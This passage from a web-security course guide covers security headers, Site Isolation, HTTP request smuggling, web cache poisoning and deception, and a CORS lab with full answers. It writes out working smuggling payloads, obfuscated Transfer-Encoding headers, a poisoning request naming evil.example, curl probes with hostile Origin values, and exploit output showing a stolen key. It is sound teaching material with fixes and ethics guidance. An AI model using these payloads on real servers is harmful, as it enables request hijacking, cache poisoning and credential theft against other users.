resp.headers["Content-Security-Policy"] = f"script-src 'nonce-{nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
html = render("page.html", csp_nonce=nonce)               # template: <script nonce="{{ csp_nonce }}">
```

**How to roll it out and detect attacks:**
1. Deploy as `Content-Security-Policy-Report-Only` first.
2. Collect `report-to` violation reports and fix the legitimate ones.
3. Switch to enforcing.
4. In steady state, a **spike of `script-src` violations from many users on one page** often means an XSS being exploited.

---

### 3.7 Security headers: a field guide (README §7)

| Header | Value you want | What it does | Notes |
|---|---|---|---|
| **`Strict-Transport-Security`** | `max-age=63072000; includeSubDomains; preload` | Browser refuses `http://` for the host (63072000 s = 2 years). Kills SSL-stripping | `preload` (built into browsers) is hard to undo. `includeSubDomains` breaks any http-only subdomain |
| **`Content-Security-Policy`** | strict nonce policy ([§3.6](#36-content-security-policy-readme-6)) | XSS mitigation; clickjacking protection via `frame-ancestors` | Use `report-to` |
| **`X-Frame-Options`** | `DENY` | Old clickjacking protection (stops your page being framed) | Replaced by `frame-ancestors`, but harmless to send |
| **`X-Content-Type-Options`** | `nosniff` | Stops **MIME sniffing**: a `text/plain` upload can't run as a script. Helps CORB/ORB | Always send it |
| **`Referrer-Policy`** | `strict-origin-when-cross-origin` (the default) or `no-referrer` | Stops tokens in URLs leaking to other sites via the `Referer` header | Never put secrets in URLs anyway |
| **`Cross-Origin-Opener-Policy`** (COOP) | `same-origin` | Cuts the `window.opener` link with cross-origin popups; isolates your window group | Needed for `crossOriginIsolated` |
| **`Cross-Origin-Embedder-Policy`** (COEP) | `require-corp` or `credentialless` | The page may only load subresources that opt in (via CORP or CORS) | With COOP: unlocks `SharedArrayBuffer` and high-resolution timers |
| **`Cross-Origin-Resource-Policy`** (CORP) | `same-origin` / `same-site` | Stops other sites embedding your resource (`<img>`, `<script>`) | Defends against Spectre-style reads of your responses |
| **`Permissions-Policy`** | `camera=(), geolocation=()` | Turns off powerful features for the page and its iframes | |
| **`Cache-Control`** | `no-store` on personalized responses | Stops shared caches and the back/forward cache storing secrets | See [§3.10](#310-web-cache-poisoning-and-deception-readme-10) |
| **`Set-Cookie`** | `__Host-`, `Secure`, `HttpOnly`, `SameSite` | See [§3.3](#33-cookies-in-detail-readme-3) | |

**Headers to remove or avoid:**
- `Server` and `X-Powered-By` version banners (minor: helps fingerprinting).
- **`X-XSS-Protection: 1; mode=block`**: the "XSS Auditor" it controlled was **removed from browsers because it created cross-site leaks**. Send `0` or leave it out.

---

### 3.8 Browser processes and Site Isolation (README §8)

#### How it works (§8.1)

**One-line idea:** Chrome splits itself into separate processes so a bug in one website's code can't reach another website's data or your computer.

**Analogy:** a building with a locked front office (the browser process) and many small sealed rooms (renderers), one per site. Rooms talk to the office only through a hatch, and the office decides what each room may have.

| Process | Job |
|---|---|
| **Browser process** (privileged) | UI, navigation, cookie jar, storage, permission decisions; brokers messages between processes |
| **Renderer processes** (sandboxed), one per site | Run the page: Blink (HTML engine) + V8 (JavaScript engine). Talk to the browser process through **Mojo IPC** (inter-process messages) |
| **Network service, GPU process, …** | Networking, graphics |

Three facts:
- **Renderers are sandboxed** (seccomp-bpf on Linux, restricted tokens on Windows). A V8 bug gives code execution *inside a renderer*, but the attacker then needs a **second bug (sandbox escape)** to reach the operating system. Exploit chains are priced accordingly.
- **Site Isolation** (Chrome 67+, on by default on desktop): each **site** gets its own renderer, **including cross-site iframes** (out-of-process iframes). Before this, `evil.example` and an embedded `bank.example` iframe shared one address space (one block of memory).
- **The browser process enforces "site locking":** the renderer for site A can only ask for site A's cookies and storage. A hacked renderer can't just request the bank's cookies.

#### How it breaks: Spectre (§8.2)

**Spectre (2018)** showed that JavaScript can read **any memory in its own process** using speculative-execution side channels and high-resolution timers.

What followed:
- SOP checks done *inside* one process are not a real boundary against these reads. **The only solid boundary is the process.**
- Hence **Site Isolation**.
- Hence **CORB/ORB** (Opaque Response Blocking): cross-origin HTML/JSON/XML that a page tries to load as `<img>` or `<script>` never even enters the attacker's renderer.
- Hence **`SharedArrayBuffer` is locked behind cross-origin isolation** (COOP `same-origin` + COEP `require-corp`), because it allows very precise timers.
- **CORP** lets a resource refuse to be loaded cross-site at all.

> **In production:** for pages with very sensitive data, send `Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Resource-Policy: same-origin` on API responses, and `X-Content-Type-Options: nosniff` with correct Content-Types so ORB can classify and block them.

#### XS-Leaks in one paragraph (§8.3)

**One-line idea:** even when SOP stops you reading a response, you can watch its side effects.

A cross-origin page can observe:
- whether a load fired `onload` or `onerror`
- timing
- the number of frames in a window (`win.length`)
- cache probing (was it already cached?)
- whether a redirect happened

Each observation leaks a bit, like "is the user logged in?" or "does a search for X return results?".

**Defenses:** `SameSite` cookies, COOP, CORP, and a server-side **Resource Isolation Policy** using Fetch Metadata headers:

```python
def resource_isolation_policy(req):
    site = req.headers.get("Sec-Fetch-Site")
    if site in (None, "same-origin", "same-site", "none"):
        return True            # old browsers / same-site / user typed the URL
    if req.headers.get("Sec-Fetch-Mode") == "navigate" and req.method == "GET" \
       and req.headers.get("Sec-Fetch-Dest") not in ("object", "embed"):
        return True            # allow plain cross-site links
    return False               # block cross-site subresources and POSTs
```

How it works: allow everything that's same-origin, same-site, or typed by the user (`none`); allow plain cross-site **link clicks** (top-level GET navigation, not into `<object>`/`<embed>`); block every other cross-site request.

What it doesn't cover: same-site attackers (sibling subdomains), and **old browsers that don't send the headers** (`None` → allowed, so it "fails open").

---

### 3.9 HTTP request smuggling (README §9)

#### How it works (§9.1)

**One-line idea:** front-end and back-end disagree about where a request ends, so the attacker hides the start of a second request inside the first, and it gets glued onto the **next user's** request.

**Analogy:** two people cutting a ribbon into pieces, one measuring with a ruler and the other counting knots. If they disagree, a leftover piece ends up attached to the next person's ribbon.

The setup:
1. A front-end (load balancer, CDN or WAF) and a back-end share a pool of **keep-alive TCP connections**.
2. Requests from many users are written **one after another** onto the same connection.
3. Each tier decides **on its own** where each request ends.
4. If they disagree, the back-end sees a request **prefix** from the attacker that gets joined to the next user's request.

#### CL.TE: front-end uses Content-Length, back-end uses Transfer-Encoding (§9.2)

The attacker sends:
```
POST / HTTP/1.1
Host: shop.example
Content-Length: 37          <- front-end: body is 37 bytes, forwards all of it
Transfer-Encoding: chunked  <- back-end: body is chunked

0                           <- back-end: chunk of size 0 = body ends HERE

GET /admin HTTP/1.1         <- back-end: this is the START of the next request
X-Ignore: X                 <- (no line ending: the victim's request line gets stuck on)
```

> **Counting the bytes:** the body is `0\r\n` + `\r\n` + `GET /admin HTTP/1.1\r\n` + `X-Ignore: X` = 3 + 2 + 21 + 11 = **37** bytes. With 35 the front-end would stop after `X-Ignore:` and treat ` X` as the start of a new request.

Step by step:
1. The front-end reads `Content-Length`, forwards all 37 bytes.
2. The back-end reads chunked: `0` = empty last chunk = request over.
3. The leftover `GET /admin HTTP/1.1\r\nX-Ignore: X` waits on the connection.
4. The next victim's request (`GET /home HTTP/1.1`, `Cookie: victim-session`) arrives on the same connection and is appended. The back-end sees:
```
GET /admin HTTP/1.1
X-Ignore: XGET /home HTTP/1.1      <- victim's request line swallowed into a junk header
Cookie: victim-session             <- victim's cookie now authenticates the attacker's /admin request
```

#### TE.CL: front-end uses Transfer-Encoding, back-end uses Content-Length (§9.3)

```
POST / HTTP/1.1
Host: shop.example
Content-Length: 4           <- back-end: body = "5c\r\n" (4 bytes)
Transfer-Encoding: chunked  <- front-end: reads chunks until the 0 chunk

5c                          <- a chunk of 0x5c = 92 bytes:
GPOST / HTTP/1.1            <-   back-end: this is a NEW request
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0

```
1. The front-end reads chunks: one 92-byte chunk, then `0`. It forwards everything.
2. The back-end reads `Content-Length: 4`: the body is just `5c\r\n`. Request over.
3. Everything after is read as a **new request**, `GPOST / ...`. Its own `Content-Length: 15` is longer than what's left (`x=1\r\n0\r\n\r\n` = 10 bytes), so it eats the first bytes of the next user's request.

(The 92 is correct: the chunk is `GPOST / HTTP/1.1\r\n` + the Content-Type line + `Content-Length: 15\r\n` + `\r\n` + `x=1` = 18 + 49 + 20 + 2 + 3 bytes.)

#### TE.TE: obfuscating Transfer-Encoding (§9.4)

Both tiers support TE, but one can be made to **not recognize** it with a slightly malformed header:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked          (space before the colon)
Transfer-Encoding: chunked
Transfer-Encoding: x                 (duplicate: which one wins?)
Transfer-Encoding:\tchunked          (tab)
X: X\nTransfer-Encoding: chunked     (bare LF instead of CRLF)
```
The tier that ignores the odd TE falls back to CL, and you're back to CL.TE or TE.CL.

#### HTTP/2 downgrade smuggling: H2.CL, H2.TE (§9.5)

- HTTP/2 frames carry **their own length**, so pure HTTP/2 end-to-end can't be smuggled this way.
- But front-ends often **downgrade** to HTTP/1.1 when talking to the back-end.
- If the front-end passes through a client-supplied `content-length` or `transfer-encoding` header, or lets CR/LF through inside an H2 header value (H2 headers are binary, so `\r\n` is just a byte), the rewritten HTTP/1.1 stream is malformed and smuggling is back.
- Source: James Kettle, "HTTP/2: The Sequel is Always Worse" (Black Hat USA 2021).

#### Impact (§9.6)

- **Bypass front-end access controls:** `/admin` is blocked at the edge but reachable through the smuggled prefix.
- **Capture other users' requests and cookies:** smuggle a request (e.g. "post comment") whose body gets the victim's request appended and **stored** where the attacker can read it.
- **Poison the response queue:** the victim gets the response meant for the attacker's smuggled request, which can be turned into cache poisoning.

#### Patched configuration (§9.7)

1. Use **HTTP/2 or HTTP/3 end-to-end** to the back-end where possible.
2. Front-end: **reject (don't "fix up")** any request with both CL and TE, multiple CLs, an obfuscated TE, or CR/LF/NUL in H2 header values. Modern nginx, HAProxy and Envoy do much of this by default; old or custom proxies often don't.
3. Back-end: the same strict parsing. **Close the connection after any framing error.**
4. If you must run an untrusted mix, disable back-end connection reuse (big performance cost).

RFC 9112 says a server *ought to* treat CL+TE as an error and must not forward both.

**What it doesn't cover:** app logic bugs.

**How to detect it:**
- requests with **both `Content-Length` and `Transfer-Encoding`**
- 400s from framing errors at the back-end
- back-end request lines starting with an odd method like **`GPOST`**
- responses delivered to the wrong session ("I saw someone else's page")
- Tools: Burp's **HTTP Request Smuggler** extension, `smuggler.py`

> **Pitfall:** smuggling probes can corrupt **real users'** requests on shared connections. Only test systems you own, in a maintenance window, using timing-based detection first.

---

### 3.10 Web cache poisoning and deception (README §10)

Both bugs come from a gap between:
- the **cache key**: what the cache thinks identifies a response (typically **method + Host + path + query**), and
- the **response inputs**: everything the origin actually used to build it (method, path, query, Host, **Cookie**, `X-Forwarded-Host`, `Accept-Language`, …).

Everything used by the origin but **not in the key** is an **unkeyed input**. Poisoning lives there.

**Analogy:** a cloakroom that hands out coats by ticket number only. If two different coats end up under the same number, the next person gets the wrong coat.

#### Cache poisoning: attacker → many victims (§10.1)

**One-line idea:** the attacker sends a request whose unkeyed input makes the response harmful, and it gets stored under a key normal users request.

Step by step:
1. Attacker sends:
```
GET /static/app.js HTTP/1.1
Host: shop.example
X-Forwarded-Host: evil.example
```
2. `X-Forwarded-Host` isn't in the key, but the app uses it to build a URL: `<script src="https://evil.example/static/lib.js">`.
3. The cache stores this response under `shop.example/static/app.js`.
4. **Every visitor** now loads the attacker's JavaScript.

Other classic unkeyed inputs:
- `X-Forwarded-Scheme` (redirect loops = DoS)
- `X-Original-URL` / `X-Rewrite-URL` (override the path)
- unkeyed query parameters (`utm_*` stripped from the key but reflected in the page)
- "fat GET" requests (a GET with a body)
- **parameter cloaking** via `;` vs `&` parsing differences

Sources: James Kettle, "Practical Web Cache Poisoning" (2018) and "Web Cache Entanglement" (2020).

**Defenses:**
- Don't use unkeyed inputs: strip `X-Forwarded-*` at the edge, or set them yourself.
- Add anything you *do* use to the key (`Vary`, CDN cache-key config).
- Cache only truly static responses.
- Run a cache-key / parameter differ in CI.

#### Cache deception: victim → attacker (§10.2)

**One-line idea:** the attacker gets the victim's **private** page stored under a URL the attacker can then fetch.

Sources: Omer Gil, "Web Cache Deception Attack" (Black Hat USA 2017). Newer delimiter and normalization variants: Mirheidari et al., USENIX Security 2020 ("Cached and Confused"), and Martin Doyhenard, "Gotta cache 'em all" (2024).

Step by step:
1. **Lure the victim** to `https://site/account/x.css` (or `/account;x.css`, `/account%23x.css`, `/account%2f..%2fx.css`).
2. **CDN rule:** "`*.css` is static → cache for everyone, key = path".
3. **Origin:** "`/account/<anything>` → the private account page", with no `Cache-Control`.
4. **Attacker:** `GET /account/x.css` → cache **HIT** → the victim's page.

**Vulnerable origin** (Lab 06.2):
```python
if route.startswith("/account"):        # prefix routing
    return self.send(200, private_html)  # no Cache-Control
```
**Vulnerable cache:**
```python
cacheable = path.endswith(STATIC_EXT)    # URL shape decides
CACHE[self.path] = response              # ignores Cache-Control, Set-Cookie, Vary
```
**Patched (both tiers):**
```python
# origin
if route == "/account": ... send(200, html, headers=[("Cache-Control","no-store, private")])
# cache
if status != 200 or "set-cookie" in h: return 0
if {"private","no-store","no-cache"} & cc.keys() or "public" not in cc: return 0
if ext in EXT_TYPES and not content_type.startswith(EXT_TYPES[ext]): return 0
```

**What the `Cache-Control` words mean** (RFC 9111):
- `no-store`: never store this anywhere.
- `private`: only the user's own browser may store it, never a shared cache.
- `no-cache`: may store, but must re-check with the origin before each use.
- `public, max-age=N`: shared caches may store it for N seconds (`s-maxage` = the same, for shared caches only).

**Why the patch works:** each tier refuses the bad combination on its own.
- The origin never answers a static-looking URL with private content, and marks all private content `no-store` anyway.
- The cache refuses anything not explicitly `public`, anything that sets a cookie, and any response whose Content-Type doesn't match the URL's extension.

**What it doesn't cover:** poisoning through unkeyed headers; private data sent as `public` by mistake; caches configured to ignore headers ("Cache Everything" rules). **Review CDN rules as code.**

**How to detect it:**
- CDN logs with `cache=HIT` for paths under logged-in route prefixes.
- Responses with `Content-Type: text/html` cached under static extensions.
- Synthetic probes (request `/<private-route>/probe.css` with a test account and alert if cacheable).

---

### 3.11 Auditing one response like an attacker (README §11)

A real-looking API response. Read it top to bottom like a reviewer:
```
HTTP/1.1 200 OK
Server: nginx/1.18.0                                                   (1)
Content-Type: application/json                                         (2)
Access-Control-Allow-Origin: https://partner.example.com.attacker.io   (3)
Access-Control-Allow-Credentials: true
Cache-Control: public, max-age=300                                     (4)
Set-Cookie: sid=91f...; Domain=example.com; Path=/                     (5)
Content-Security-Policy: script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net   (6)
X-Frame-Options: SAMEORIGIN

{"user":"alice","email":"alice@example.com","api_token":"tok_..."}
```

| # | What you see | What it means | Fix |
|---|---|---|---|
| 1 | Version banner | Minor: helps find known CVEs (e.g. old nginx with smuggling bugs) | Hide versions; more importantly, patch |
| 2 | No `X-Content-Type-Options: nosniff` | JSON could be sniffed or embedded; ORB has less to work with | Add `nosniff` everywhere |
| 3 | ACAO echoes an attacker-looking origin, with credentials | The server reflects, or uses a broken prefix/regex check. **Any site can read `api_token`** | Exact-match allowlist + `Vary: Origin` |
| 4 | `public, max-age=300` on a personal response | A shared cache may store alice's token and give it to the next person for 300 s | `Cache-Control: no-store, private` |
| 5 | `Domain=example.com`, no `Secure`/`HttpOnly`/`SameSite` | Sent to every subdomain and over http, readable by JS, only Lax-by-default | `__Host-sid=...; Path=/; Secure; HttpOnly; SameSite=Lax` |
| 6 | CSP with `'unsafe-inline'` and a public CDN | Almost no XSS protection; jsDelivr serves any npm/GitHub file | Nonce + `strict-dynamic` + `object-src 'none'` + `base-uri 'none'` |
| — | A token in the JSON body at all | Anything that can read this response (XSS, CORS bug, cache) gets a long-lived credential | Don't return secrets you don't need; use short-lived, scoped tokens |

A quick command-line habit:
```bash
# probe CORS with hostile origins
for o in https://evil.example null https://app.example.com.evil.example; do
  printf '%-45s ' "$o"; curl -s -o /dev/null -D - -H "Origin: $o" https://target/api/me | grep -i '^access-control-allow-origin' || echo '(none)'
done
# check caching and cookie attributes
curl -sI https://target/account | grep -Ei 'cache-control|set-cookie|vary|content-security-policy'
```
- `-D -` prints response headers; `-o /dev/null` throws the body away. If any hostile origin is echoed back, that's a finding.
- `-sI` sends a HEAD request and shows only headers.

> **In production:** turn these checks into an automated **"header contract" test in CI** (Module 12). Check every route, including 4xx/5xx errors and redirects, for `nosniff`, a correct `Cache-Control`, cookie attributes, and no reflected CORS. Headers break silently when someone adds a new framework or proxy.

#### Worked differential: why `Vary` matters for CORS

Without `Vary: Origin`, a cache stores one copy, whatever origin first asked:

| Time | Request | What happens |
|---|---|---|
| t0 | `GET /api/config`, `Origin: https://app.example` | 200, `ACAO: https://app.example`, **cached** |
| t1 | Same URL, `Origin: https://admin.example` | Served from cache with `ACAO: https://app.example` → admin's fetch **fails** (availability bug) |
| t0' | Attacker, `Origin: https://evil.example`, reflective policy | `ACAO: evil` gets cached |
| t1' | Victim on app.example | ACAO mismatch → the app is broken; or, for public data, evil.example keeps reading a cached response |

**`Vary: Origin` makes the cache store one copy per Origin value**, so everyone gets headers computed for them.

---

### 3.12 Further reading and ethics

**Further reading (from the README):**
- RFC 9110 (HTTP semantics), RFC 9111 (caching), RFC 9112 (HTTP/1.1 framing; §6 on CL/TE), RFC 9113 (HTTP/2)
- WHATWG Fetch Standard (CORS protocol, CORS check, preflight): https://fetch.spec.whatwg.org/
- WHATWG URL Standard: https://url.spec.whatwg.org/ and RFC 3986
- RFC 6265 and draft-ietf-httpbis-rfc6265bis (cookies, SameSite, prefixes)
- W3C Content Security Policy Level 3; W3C Trusted Types
- Weichselbaum, Spagnuolo, Lekies, Janc, "CSP Is Dead, Long Live CSP!", ACM CCS 2016
- Lekies et al., "Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets", ACM CCS 2017
- Reis, Moshchuk, Oskov, "Site Isolation", USENIX Security 2019
- Kocher et al., "Spectre Attacks", IEEE S&P 2019
- James Kettle (PortSwigger): "HTTP Desync Attacks" (2019), "HTTP/2: The Sequel is Always Worse" (2021), "Practical Web Cache Poisoning" (2018)
- Omer Gil, "Web Cache Deception Attack", Black Hat USA 2017; Mirheidari et al., "Cached and Confused", USENIX Security 2020
- Orange Tsai, "A New Era of SSRF: Exploiting URL Parser in Trending Programming Languages", Black Hat USA 2017
- PortSwigger Web Security Academy (free labs on CORS, smuggling, cache poisoning): https://portswigger.net/web-security
- XS-Leaks wiki: https://xsleaks.dev/ ; web.dev articles on Fetch Metadata and COOP/COEP

**Ethics and law:** only test systems you own or are explicitly authorized to test. All labs bind to `127.0.0.1`. **Request smuggling and cache poisoning are especially dangerous on live systems:** one probe can corrupt or poison responses for **other, real users**, turning an authorized test into an incident. Use bug bounty programs that explicitly allow these bug classes and follow their rules (many forbid cache poisoning of production). Prefer timing-based or self-only detection. Unauthorized testing is illegal in most places (CFAA in the US, Computer Misuse Act in the UK, and equivalents elsewhere).

---

## 4. Labs, with full answers

Each lab has the same pattern: attack `vulnerable/`, then fix it, and `bash test.sh` checks that the exploit **works against `vulnerable/` and fails against `patched/`**, and that the real use still works after the fix. `make test-labs M=06` from the repo root runs both (on Linux or a Mac). Both labs use only the Python standard library and bind `127.0.0.1`.

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| 06.1 CORS reflected origin | Steal an API key cross-origin (including from `Origin: null`); fix with exact allowlist + `Vary`; browser enforcement simulated in Python | ★★☆☆☆ | 45–60 min |
| 06.2 Web cache deception | Get a victim's private page cached by a toy CDN and read it anonymously; fix origin routing, `Cache-Control`, and the cache | ★★★☆☆ | 60–90 min |

### Lab 06.1: CORS reflected Origin with credentials

[LAB.md](../modules/06-web-fundamentals/labs/cors-reflected-origin/LAB.md) · [SOLUTION.md](../modules/06-web-fundamentals/labs/cors-reflected-origin/SOLUTION.md) · Easy · 45–60 min · port **19061** · folder `modules/06-web-fundamentals/labs/cors-reflected-origin`

**Goal:** an account API returns the logged-in user's API key from `GET /api/account`. Show that a page on **any** origin (even `null`) can read alice's key from her browser, then fix the server, and prove the real front-end `https://app.bank.example` still works.

**The files:**
- `vulnerable/server.py`: the account API. User `alice` / password `alice-pw`, email `alice@bank.example`, API key `sk_live_alice_7f3c9a1e`.
- `patched/server.py`: the fixed version, same interface.
- `exploit/browser_sim.py`: a small model of what a browser decides for a cross-origin `fetch(..., {credentials:"include"})`. No real browser needed.
- `exploit/exploit.py`: logs alice in, then tries to read her key from four attacker origins.

**What `browser_sim.py` models: three separate browser decisions:**
1. **Cookie attached?** SameSite rules (RFC 6265bis). Cookies with no SameSite count as Lax.
2. **Preflight needed, and does it pass?** For non-simple requests, `OPTIONS` first.
3. **May JavaScript read the response?** The Fetch spec CORS check (`cors_check()`).

Its simplifications (stated in the file): "site" = the last two DNS labels (real browsers use the PSL); the `Secure` attribute is ignored because the lab runs on plain HTTP.

**The bug** (`vulnerable/server.py`):
- `add_cors_headers()`, **lines 33–39**: copies any `Origin` into `Access-Control-Allow-Origin` and always adds `Access-Control-Allow-Credentials: true`. That tells the browser "whoever made this request may read this credentialed response".
- **Line 87:** the session cookie is `session=<token>; Path=/; HttpOnly; Secure; SameSite=None`. `SameSite=None` means the browser **does** send it on cross-site requests. (`HttpOnly` doesn't help: the attacker never needs to *read* the cookie, only get the browser to *send* it.)
- `do_OPTIONS()`, **lines 41–50**: the preflight echoes back any requested headers and allows `GET, POST, PUT, DELETE` to everyone, cached for 600 s.

**The attack, step by step** (real output, run while writing this sheet; `Server`/`Date` lines are trimmed in places, and the `Server` line shows your Python version):

1. Start the server and log in:
```bash
cd modules/06-web-fundamentals/labs/cors-reflected-origin
python3 vulnerable/server.py 19061 &
TOK=$(curl -si -X POST localhost:19061/login -d '{"username":"alice","password":"alice-pw"}' | grep -o 'session=[^;]*')
```
2. Pretend to be an attacker origin (`curl` lets you set `Origin` by hand):
```bash
curl -si localhost:19061/api/account -H 'Origin: https://evil.example' -H "Cookie: $TOK"
```
```
HTTP/1.0 200 OK
Server: AccountAPI/1.0 Python/3.15.3
Content-Type: application/json
Content-Length: 85
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}
```
   **What the browser concludes:** "evil.example is explicitly allowed to read this credentialed response." It hands the JSON to the attacker's script. (`curl` always shows the body, because curl doesn't enforce CORS. Look at the headers to see what a browser would do.)
3. `Origin: null` gives the same result: `Access-Control-Allow-Origin: null` + `ACAC: true`. Pages that send `null`: sandboxed iframes without `allow-same-origin`, `data:` URLs, local `file:` pages, some cross-origin redirect chains.
4. Look at the preflight:
```bash
curl -si -X OPTIONS localhost:19061/api/account -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: PUT' -H 'Access-Control-Request-Headers: content-type,x-anything'
```
```
HTTP/1.0 204 No Content
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type,x-anything
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
Access-Control-Max-Age: 600
```
   It says yes to everything, even a header it has never heard of (`x-anything`), and the browser would cache that permission for 600 s. An attacker page could send state-changing `PUT`/`DELETE` too.
5. Run the browser-simulating exploit: `python3 exploit/exploit.py 19061`. It tries four attacker origins, each chosen to beat a different broken fix:

| Origin | Beats |
|---|---|
| `https://evil.example` | nothing checked at all |
| `null` | an allowlist containing `"null"` |
| `https://app.bank.example.evil.example` | a `startswith("https://app.bank.example")` check |
| `https://evilbank.example` | an `endswith("bank.example")` check |

Real output against `vulnerable/` (from `bash test.sh`):
```
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS CAN read response: origin reflected/allowed with credentials
    -> stolen api_key = sk_live_alice_7f3c9a1e
[*] attacker page at Origin: null
    ... (same four lines)
[*] attacker page at Origin: https://app.bank.example.evil.example
    ... (same)
[*] attacker page at Origin: https://evilbank.example
    ... (same)
[*] non-simple PUT from evil.example:
    preflight passed
    cookie attached (SameSite allowed it)
    server answered 501
    JS blocked from reading: expected exactly one ACAO header, got []
EXPLOIT SUCCEEDED (origin https://evilbank.example read sk_live_alice_7f3c9a1e)
```
Reading it:
- `cookie attached` = decision 1: `SameSite=None` lets the cookie travel cross-site.
- `server answered 200` = the server processed the request as alice. **CORS never stops this.**
- `JS CAN read response` = decision 3: the CORS check passed.
- The `PUT` passed the preflight, so the real PUT **was sent** with alice's cookie. The server has no `do_PUT`, so Python replies `501` with no CORS headers, which is why that read is blocked. The point is that the preflight let it through; on a real API with a PUT route that would be a cross-origin state change. (This probe doesn't affect the exit code.)
- Exit code `0` = exploit worked.

**The fix** (`patched/server.py`):
```python
ALLOWED_ORIGINS = frozenset({"https://app.bank.example"})
ALLOWED_METHODS = "GET, POST"
ALLOWED_HEADERS = "Content-Type"

def add_cors_headers(self):
    self.send_header("Vary", "Origin")
    origin = self.headers.get("Origin")
    if origin is not None and origin in ALLOWED_ORIGINS:
        self.send_header("Access-Control-Allow-Origin", origin)
        self.send_header("Access-Control-Allow-Credentials", "true")
    # otherwise: send NO ACAO header at all
```
Plus: `do_OPTIONS()` returns **403** for unknown origins, and only grants `GET, POST` and `Content-Type`; every JSON response gets `Cache-Control: no-store`.

| Change | Why it closes the hole |
|---|---|
| `origin in ALLOWED_ORIGINS` (a `frozenset`) | Exact string match, like the browser. No parsing, so `evilbank.example`, `app.bank.example.evil.example` and `null` all fail |
| No ACAO when not allowed | Missing ACAO = CORS check fails = read blocked. Never send `ACAO: null` or a "default" origin |
| `Vary: Origin` | The response depends on Origin, so shared caches key on it |
| Preflight 403 + fixed method/header lists | Non-simple requests from attackers are never sent at all; no more echoing arbitrary headers |
| `Cache-Control: no-store` | Private account data shouldn't be stored by any cache |

After the fix (real output):
```
$ curl -si localhost:19061/api/account -H 'Origin: https://evil.example' -H "Cookie: $TOK"
HTTP/1.0 200 OK
Server: AccountAPI/1.1 Python/3.15.3
Content-Type: application/json
Content-Length: 85
Cache-Control: no-store
Vary: Origin

{"user": "alice", "email": "alice@bank.example", "api_key": "sk_live_alice_7f3c9a1e"}

$ curl -si -X OPTIONS localhost:19061/api/account -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: PUT'
HTTP/1.0 403 Forbidden
Vary: Origin
Content-Length: 0
```
The server **still answers 200 with the data**, but with **no ACAO header**. A browser fails the check at rule 1 and the attacker's JS gets a `TypeError`. That's correct: CORS controls reading in the browser, nothing more. (A non-browser client like curl reads it, but it would need alice's cookie, and then it's just alice using her own API.)

Exploit against `patched/` (real output):
```
[*] attacker page at Origin: https://evil.example
    cookie attached (SameSite allowed it)
    server answered 200
    JS blocked from reading: expected exactly one ACAO header, got []
... (same for null, app.bank.example.evil.example, evilbank.example)
[*] non-simple PUT from evil.example:
    preflight FAILED (403, expected exactly one ACAO header, got []); actual request never sent
EXPLOIT FAILED
== legit client vs patched ==
  cookie attached (SameSite allowed it)
  server answered 200
  JS CAN read response: origin reflected/allowed with credentials
LEGIT CLIENT OK
PASS: exploit works on vulnerable, blocked on patched, legit origin still works
```
Notice the cookie is **still attached** and the server **still answers 200**. That's exactly why CORS isn't a CSRF defense.

**What the fix doesn't cover:**
- **CSRF.** Simple requests (GET, form-encoded POST) are still *sent* with alice's cookie. The lab keeps `SameSite=None` on purpose, so the CORS fix is the only thing blocking the read; in real life prefer `SameSite=Lax`. A form POST to `/transfer` would still go through: you need SameSite, CSRF tokens, or Origin checks (Module 08).
- **XSS on an allowlisted origin**: the attacker *is* that origin.
- **Non-browser clients**: CORS isn't authentication.
- **Plain-HTTP origins**: allowlisting `http://app.bank.example` lets a network attacker inject script into it.

**Detection ideas:**
- Access logs: authenticated requests to sensitive JSON endpoints with an `Origin` not on the allowlist, especially `Origin: null`.
- CI: send `Origin: https://evil.example` to every route; fail if any response echoes it.
- DAST (Burp, ZAP) flags "CORS arbitrary origin trusted". Run them in staging.

**What test.sh checks:** on port 19061, three runs, each with a fresh server:
1. exploit vs `vulnerable/` must exit **0** (key stolen),
2. exploit vs `patched/` must exit **1** (blocked),
3. `exploit.py --legit` vs `patched/` must exit **0** (`https://app.bank.example` can still read).

The third check means a "fix" that blocks *everyone* (removing CORS entirely) fails. **Result here: PASS** (macOS, Python 3.15.3).

**Common mistakes:**

| Symptom | Cause | Fix |
|---|---|---|
| `Address already in use` | A server from an earlier step still runs on 19061 | `kill %1` or `pkill -f "server.py 19061"` |
| curl shows the key even against `patched/` | Expected: curl doesn't enforce CORS | Look at the headers: no ACAO = a browser blocks it |
| `{"error": "login required"}` | `$TOK` empty or from an earlier server run (sessions are in memory) | Log in again after every restart |
| test.sh says `legit=1` | You removed CORS for everyone, or misspelled the origin (trailing slash, http vs https) | Exactly `https://app.bank.example` (an origin has no path) |
| An `endswith("bank.example")` patch still loses | `https://evilbank.example` ends with that | Exact set; if you need subdomains, an anchored, escaped regex: `^https://([a-z0-9-]+\.)?bank\.example$` |
| You allowlisted `"null"` for local testing | `null` = every sandboxed iframe on the internet | Never allowlist `null` |

**Stretch goals:** add a regex allowlist and find the bug when you forget to escape the dot or anchor it; put the cache-deception proxy in front and show CORS-header cache poisoning when `Vary: Origin` is missing; model Private Network Access in `browser_sim.py`.

### Lab 06.2: Web cache deception with a toy CDN

[LAB.md](../modules/06-web-fundamentals/labs/web-cache-deception/LAB.md) · [SOLUTION.md](../modules/06-web-fundamentals/labs/web-cache-deception/SOLUTION.md) · Medium · 60–90 min · ports **19062** (origin) and **19063** (caching proxy) · folder `modules/06-web-fundamentals/labs/web-cache-deception`

**Goal:** a site sits behind a caching reverse proxy (a stand-in for a CDN). Get the victim's private page, with their API key, stored in the shared cache under a URL you choose, then read it with no cookies. Fix **both** tiers and prove static files are still cached.

**The files:**
- `vulnerable/app.py`: the origin. User `victim` / password `hunter2`, API key `AKIA-VICTIM-SECRET-0042`.
